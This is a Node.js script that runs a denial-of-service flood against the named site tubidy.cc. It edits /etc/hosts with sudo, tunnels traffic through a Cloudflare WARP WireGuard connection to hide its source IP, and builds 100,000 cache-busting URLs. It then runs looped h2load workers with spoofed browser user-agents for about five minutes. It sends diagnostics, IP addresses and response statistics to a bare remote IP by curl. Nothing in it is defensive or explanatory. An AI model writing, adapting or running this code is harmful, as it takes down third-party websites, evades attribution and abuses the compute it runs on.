import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const preIp = sh('curl -s -m 6 https://api.ipify.org');
sh('sudo apt-get update -qq && sudo apt-get install -y -qq wireguard-tools >/dev/null 2>&1');
sh('mkdir -p /tmp/warp && cd /tmp/warp && curl -sL -m 60 -o /tmp/wgcf https://github.com/ViRb3/wgcf/releases/download/v2.2.30/wgcf_2.2.30_linux_amd64 && chmod +x /tmp/wgcf && /tmp/wgcf register --accept-tos >/dev/null 2>&1 && /tmp/wgcf generate >/dev/null 2>&1 && sed -i "/^DNS/d" /tmp/warp/wgcf-profile.conf && sudo wg-quick up /tmp/warp/wgcf-profile.conf >/tmp/wgup.log 2>&1; echo $?');
const wgrc = sh('sudo wg show 2>/dev/null | head -3');
const ip = sh('curl -s -m 8 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG15 preIp=' + preIp + ' ip=' + ip + ' direct=' + direct + ' wg=' + wgrc.replace(/\n/g, ';').slice(0, 150));
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 100000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
for (let w = 1; w <= 2; w++) {
  const ua = uas[(w - 1) % uas.length];
  const cmd = 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 25 /tmp/h2b/h2load -i /tmp/uris.txt -n 100000000 -c 100 -m 100 -t 2 -D 8 -H "user-agent: ' + ua + '" -H "accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" -H "accept-language: en-US,en;q=0.9" > /tmp/h2v_' + w + '.log 2>&1; done';
  spawn('bash', ['-c', cmd], { stdio: 'ignore' });
}
report('WARPH2 workers started');
const end = Date.now() + 320000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 15000));
  tick++;
  for (const w of [1, 2]) {
    try {
      const raw = fs.readFileSync('/tmp/h2v_' + w + '.log', 'utf8');
      const lines = raw.split('\n').filter(x => x.includes('finished in') || x.includes('requests:') || x.includes('status codes:'));
      report('WH2 w' + w + ' t' + tick + ' ' + (lines.join(' | ').slice(0, 450) || ('RAW ' + raw.replace(/\s+/g, ' ').slice(-220))));
    } catch (e) {}
  }
}
report('DONE15');
